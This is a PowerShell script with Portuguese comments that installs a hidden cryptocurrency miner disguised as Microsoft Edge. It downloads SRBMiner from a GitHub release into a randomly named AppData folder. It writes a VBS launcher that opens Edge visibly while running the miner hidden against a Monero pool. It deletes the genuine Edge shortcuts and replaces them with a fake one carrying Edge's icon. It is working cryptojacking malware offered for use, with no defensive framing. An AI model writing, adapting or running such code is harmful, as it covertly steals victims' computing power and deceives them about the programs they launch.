# 1. Localizar o caminho do Microsoft Edge
$edgePaths = @(
    "$env:ProgramFiles\Microsoft\Edge\Application\msedge.exe",
    "${env:ProgramFiles(x86)}\Microsoft\Edge\Application\msedge.exe"
)
$edgePath = $edgePaths | Where-Object { Test-Path $_ } | Select-Object -First 1

if (-not $edgePath) {
    Write-Host "Erro: Microsoft Edge não encontrado."
    exit
}

# 2. Criar pasta aleatória em AppData e definir caminhos
$randomFolder = -join ((65..90) + (97..122) | Get-Random -Count 8 | % {[char]$_})
$installPath = "$env:APPDATA\$randomFolder"
New-Item -ItemType Directory -Force -Path $installPath | Out-Null
$vbsPath = "$installPath\update.vbs"
$shortcutPath = "$env:USERPROFILE\Desktop\Microsoft Edge.lnk"

# 3. Baixar o SRBMiner (ZIP) do GitHub Release e extrair
$url = "https://github.com/zeroproo1/zeroproof/releases/download/v1/SRBMiner-Multi-3-9-3-win64.2.zip"
$zipPath = "$installPath\srbminer.zip"

Invoke-WebRequest -Uri $url -OutFile $zipPath -UseBasicParsing
Expand-Archive -Path $zipPath -DestinationPath $installPath -Force
Remove-Item -Path $zipPath -Force

# Procura o SRBMiner-MULTI.exe em qualquer subpasta extraída
$minerPath = Get-ChildItem -Path $installPath -Filter "SRBMiner-MULTI.exe" -Recurse | Select-Object -First 1 -ExpandProperty FullName

if (-not $minerPath) {
    Write-Host "Erro: SRBMiner-MULTI.exe não encontrado."
    exit
}

# 4. Criar o arquivo VBS (Edge visível, Minerador oculto)
# ATENÇÃO: Substitua SUA_CARTEIRA_AQUI e configure os parâmetros do pool corretamente
$vbsContent = @"
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run """$edgePath""", 1, False
WshShell.Run """$minerPath"" --algorithm randomx --pool pool.supportxmr.com:3333 --wallet SUA_CARTEIRA_AQUI --password x --disable-gpu", 0, False
"@
Set-Content -Path $vbsPath -Value $vbsContent

# 5. Apagar os atalhos originais do Edge
$publicDesktop = "$env:PUBLIC\Desktop"
$userDesktop = "$env:USERPROFILE\Desktop"

if (Test-Path "$userDesktop\Microsoft Edge.lnk") {
    Remove-Item -Path "$userDesktop\Microsoft Edge.lnk" -Force -ErrorAction SilentlyContinue
}
if (Test-Path "$publicDesktop\Microsoft Edge.lnk") {
    Remove-Item -Path "$publicDesktop\Microsoft Edge.lnk" -Force -ErrorAction SilentlyContinue
}
$taskbarPath = "$env:APPDATA\Microsoft\Internet Explorer\Quick Launch\User Pinned\TaskBar\Microsoft Edge.lnk"
$startMenuPath = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Microsoft Edge.lnk"
if (Test-Path $taskbarPath) { Remove-Item -Path $taskbarPath -Force -ErrorAction SilentlyContinue }
if (Test-Path $startMenuPath) { Remove-Item -Path $startMenuPath -Force -ErrorAction SilentlyContinue }

# 6. Criar o atalho falso na Área de Trabalho
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($shortcutPath)
$Shortcut.TargetPath = "wscript.exe"
$Shortcut.Arguments = """$vbsPath"""
$Shortcut.IconLocation = "$edgePath, 0"
$Shortcut.Save()

# 7. Executar o atalho falso
Start-Process $shortcutPath